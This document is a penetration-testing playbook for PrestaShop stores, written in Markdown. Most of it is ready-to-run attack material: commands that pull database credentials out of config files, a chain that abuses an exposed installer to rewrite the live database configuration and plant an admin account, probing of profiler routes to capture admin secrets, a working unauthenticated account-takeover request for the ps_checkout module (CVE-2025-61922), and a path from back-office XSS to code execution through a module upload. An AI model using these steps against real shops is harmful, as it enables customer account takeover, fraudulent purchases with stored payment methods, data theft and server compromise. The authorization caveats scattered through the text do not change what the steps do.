# PrestaShop Field Playbook

## Local database settings extraction

**When to use:** Authorized local filesystem access to the application tree (shell, backup archive, container volume, or leaked source disclosure). Treat any recovered credentials as secrets.

**Preconditions:** PrestaShop >= 1.7 stores DB config in `app/config/parameters.php`; 1.6 and older use `config/settings.inc.php`. Needs read access to the web root path.

**Actions:**

1. Locate the config file for the deployed version:
   ```bash
   ls -l app/config/parameters.php config/settings.inc.php 2>/dev/null
   ```
2. Extract the connection values without printing them into logs or shell history:
   ```bash
   grep -E "_database_(server|name|user|password)" app/config/parameters.php 2>/dev/null
   ```
   Older layout:
   ```bash
   grep -E "\\\$_DB_(SERVER|NAME|USER|PASSWORD)" config/settings.inc.php 2>/dev/null
   ```
3. Review permissions; world-readable config files are themselves a finding:
   ```bash
   stat -c '%a %U:%G %n' app/config/parameters.php config/settings.inc.php 2>/dev/null
   ```
4. Treat `database_user` / `database_password` as secrets, not as OS credentials. A DB login yields only what that account is granted.
5. Enumerate the credential's actual scope rather than assuming database root:
   ```bash
   mysql -h <db_host> -u <db_user> -p -e "SHOW DATABASES; SELECT user,host FROM mysql.user;" 2>/dev/null
   ```
6. Check for retained account and settings history in the DB or in backups (account tables, password-reset tokens, order/customer PII, historical config rows) relevant to the investigation.

## Exposed installer detection and database configuration rewrite

**When to use:** Black-box or gray-box assessment of a live shop's deployment hygiene. The installer left reachable after deployment is a high-impact finding, regardless of renamed admin folders.

**Preconditions:** Base URL of the shop. Destructive steps (installer submission) require an authorized disposable environment only.

**Actions:**

1. Probe both installer paths:
   ```bash
   base=https://shop.example
   for path in install install-dev; do
     curl -sS -L -o /dev/null -w '%{http_code} %{url_effective}\n' "$base/$path/"
   done
   ```
2. Confirm the response is the installation wizard, not a storefront fallback. A `200` alone is not proof — check body markers:
   ```bash
   curl -sS -L "$base/install/" | grep -iE "install|prestashop|wizard|installer" | head -20
   ```
3. Note version-dependent exposure: PrestaShop 9.2 removes only `/install/` after successful installation and leaves `/install-dev/` present. Treat `/install-dev/` as in-scope on all versions.
4. Enumerate the wizard's steps without submitting them:
   ```bash
   curl -sS -L "$base/install-dev/index.php?step=configure" -o /tmp/idx.html
   grep -oE "step=[a-zA-Z_]+" /tmp/idx.html | sort -u
   ```
5. Understand the impact chain before testing further:
   - The database step stores `dbServer`, `dbName`, `dbLogin`, `dbPassword` in the installer session.
   - `?step=process&generateSettingsFile=1` invokes `processGenerateSettingsFile()` and rewrites `app/config/parameters.php` from those session values — even on an already-installed shop.
6. In the disposable environment only, complete the wizard pointed at an attacker-controlled MySQL instance, then invoke the settings-file generation to replace the live database configuration:
   ```bash
   curl -sS -L -c /tmp/inst.jar -b /tmp/inst.jar "$base/install-dev/index.php" -o /dev/null
   curl -sS -L -c /tmp/inst.jar -b /tmp/inst.jar \
     "$base/install-dev/index.php?step=process&generateSettingsFile=1" -D- | head -40
   ```
7. Expect the running storefront to now use the replacement database, which contains an attacker-controlled administrator account. Escalate admin access to code execution via module upload (see module-upload path below). The original database is not required for takeover, but the rewrite interrupts the live shop — expected in a disposable environment.
8. If a writable module upload path was found, complete the chain and verify persistence across requests.

**Reporting note:** Distinguish the read-only reachability finding (safe to test against production) from the settings-file rewrite (destructive).

## Back-office Symfony debug profiler

**When to use:** The back-office folder path is unknown or obfuscated, or admin request capture is needed. Captured admin requests can disclose session data and secrets.

**Preconditions:** Know or can guess the admin path (common: `/admin123/`, `/admin/`); the Symfony profiler routes are typically under the admin prefix.

**Actions:**

1. Discover the admin path:
   ```bash
   for p in admin admin123 administration admin-panel backend; do
     curl -sS -L -o /dev/null -w "%{http_code} $p\n" "$base/$p/"
   done
   ```
2. Probe profiler endpoints under the discovered prefix:
   ```bash
   for p in _profiler _profiler/latest _profiler/search _profiler/phpinfo; do
     curl -sS -L -o /dev/null -w "%{http_code} %{size_download} $p\n" "$base/$admin/$p"
   done
   ```
3. Capture admin traffic with the profiler enabled and inspect the stored request list for cookies, tokens, and API keys.
4. Do not conclude profiling is disabled from a missing debug toolbar — check the profiler routes directly as above; the toolbar is a separate artifact from the profiler.

## ps_checkout ExpressCheckout silent login account takeover (CVE-2025-61922)

**When to use:** Unauthenticated testing of a storefront that ships the `ps_checkout` module, to demonstrate customer-account takeover without credentials.

**Preconditions / affected versions:**
- Vulnerable: `ps_checkout` >= 1.3.0, < 4.4.1 and >= 5.0.0, < 5.0.5.
- Fixed: 4.4.1 and 5.0.5. Confirm the installed module version before testing; the flow does not apply to fixed releases.
- Endpoint: `POST /module/ps_checkout/ExpressCheckout`, unauthenticated, `Content-Type: application/json`.

**Actions:**

1. Determine the module version:
   ```bash
   curl -sS "$base/modules/ps_checkout/config.xml" | grep -iE "<version>|<name>"
   ```
2. Collect a registered customer email (admin accounts are separate and not affected by this flow).
3. Send the unauthenticated POST. Payload shape is `orderID` plus the victim email in `order.payer.email_address`:
   ```http
   POST /module/ps_checkout/ExpressCheckout HTTP/1.1
   Host: shop.example
   Content-Type: application/json
   Content-Length: 72

   {"orderID":"1","order":{"payer":{"email_address":"victim@example.com"}}}
   ```
   ```bash
   curl -sS -i -c /tmp/victim.jar -X POST "$base/module/ps_checkout/ExpressCheckout" \
     -H 'Content-Type: application/json' \
     -d '{"orderID":"1","order":{"payer":{"email_address":"victim@example.com"}}}'
   ```
4. Retry across several `orderID` values if the first is rejected; the controller validates only `orderID`, and the email is what drives the lookup.
5. Validate the takeover by replaying the captured cookies against an authenticated-only customer page:
   ```bash
   curl -sS -b /tmp/victim.jar "$base/my-account" -o /tmp/acct.html
   grep -iE "logout|my-account|addresses|order" /tmp/acct.html | head -20
   ```
6. Interpret results correctly: the customer context is updated even when the endpoint returns `500`. Session-cookie behavior and a successful authenticated replay are the proof — not the HTTP status code.
7. Assess downstream impact from the shop's data and actions: exposure of customer PII, and purchases executed with payment methods already stored on the account.
8. Root cause for the report: `ExpressCheckout.php` accepts attacker JSON and validates only `orderID`; it builds `ExpressCheckoutRequest` and calls `ExpressCheckoutAction::execute()`, which invokes `CustomerAuthenticationAction::execute()` when no customer is logged in — effectively `customerExists()` followed by `context->updateCustomer(new Customer($id))` with no password or token check. `ExpressCheckoutRequest::getPayerEmail()` reads the attacker-controlled `order.payer.email_address`.

## Back-office XSS to RCE via module upload

**When to use:** An authenticated back-office XSS has been established and the goal is to convert it into persistent code execution through a legitimate admin feature.

**Preconditions:** Valid administrator session in a back-office browser context; a stored XSS vector in the back office (reflected or stored); module upload permitted to admins.

**Actions:**

1. Establish the XSS execution context: confirm the injected script runs with the administrator's cookies and same-origin privileges in the back-office origin.
2. Drive the module-upload flow from that context — the PrestaXSRF `PSUploadModule()` workflow automates the cross-site request forgery chain that causes an authenticated administrator's browser to upload a malicious module.
3. Verify the upload landed under the module directory and that the module is enabled:
   ```bash
   ls -l modules/<uploaded_module>
   ```
4. Verify code execution by triggering the module's entry point (controller or hook) and confirming the callback, e.g. a marker written to a web-accessible path:
   ```bash
   curl -sS -o /dev/null -w '%{http_code}\n' "$base/module/<uploaded_module>/<entrypoint>?probe=1"
   ```
5. Confirm persistence: the payload executes on later requests without the XSS firing again, since the malicious module remains installed and enabled in the back office.
6. Clean up: remove the module via the back office (not by filesystem deletion) so activation state and caches stay consistent, and record the artifact hashes before removal.

## Version and behavior reference

| Item | Detail |
|---|---|
| DB config path | `app/config/parameters.php` (>= 1.7); `config/settings.inc.php` (< 1.7) |
| Installer paths | `/install/` (release package), `/install-dev/` (source checkout) |
| PrestaShop 9.2 change | Removes only `/install/` post-install; `/install-dev/` remains |
| Installer settings write | `?step=process&generateSettingsFile=1` → `processGenerateSettingsFile()` rewrites `app/config/parameters.php` |
| Installer session DB fields | `dbServer`, `dbName`, `dbLogin`, `dbPassword` |
| ps_checkout endpoint | `POST /module/ps_checkout/ExpressCheckout` (JSON) |
| CVE-2025-61922 vulnerable | `>= 1.3.0, < 4.4.1` and `>= 5.0.0, < 5.0.5` |
| CVE-2025-61922 fixed | `4.4.1`, `5.0.5` |
| Attacker-controlled field | `order.payer.email_address` → `ExpressCheckoutRequest::getPayerEmail()` |
| Profile routes | `/_profiler`, `/_profiler/latest`, `/_profiler/search`, `/_profiler/phpinfo` under the admin prefix |
